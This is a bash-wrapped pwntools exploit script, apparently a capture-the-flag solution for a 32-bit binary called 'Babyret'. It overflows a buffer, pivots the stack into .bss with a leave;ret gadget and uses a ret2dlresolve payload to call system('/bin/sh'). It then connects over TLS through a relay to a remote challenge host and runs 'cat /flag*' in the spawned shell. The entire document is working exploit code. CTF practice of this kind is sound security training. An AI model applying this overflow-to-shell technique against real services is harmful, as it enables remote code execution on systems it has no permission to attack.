#!/bin/bash
cd /home/kali/ctf/Babyret
python3 <<'PYEOF'
from pwn import *
context(arch='i386', os='linux', log_level='info')
elf = ELF('./pwn')
HOST = '192.168.110.1'   # 宿主机 relay
PORT = 10000
SNI  = 'jp2ombzahavcdup64v2zntxln4.env.ctf2.wetolink.com'   # 远程 SNI

LEAVE_RET = 0x804848b
PLT0 = 0x8048310
SCANF_BSS = 0x804A060
PIVOT = 0x804A900
DL_DATA = 0x804A940

stage1 = b'A'*42 + p32(PIVOT) + p32(LEAVE_RET) + b'B'*14
dl = Ret2dlresolvePayload(elf, symbol='system', args=['/bin/sh'], data_addr=DL_DATA)
binsh = dl.data_addr + dl.payload.index(b'/bin/sh')
chain = p32(0) + p32(PLT0) + p32(dl.reloc_index) + p32(0xdeadbeef) + p32(binsh)
stage2 = b'A'*(PIVOT-SCANF_BSS) + chain + b'A'*(DL_DATA-PIVOT-len(chain)) + dl.payload

io = remote(HOST, PORT, ssl=True, sni=SNI)
io.send(stage1)
sleep(0.2)
io.sendline(stage2)
sleep(0.6)
io.sendline(b'cat /flag* 2>&1; echo DONE')
data = io.recvrepeat(3)
print(data.decode('latin-1', 'replace'))
PYEOF
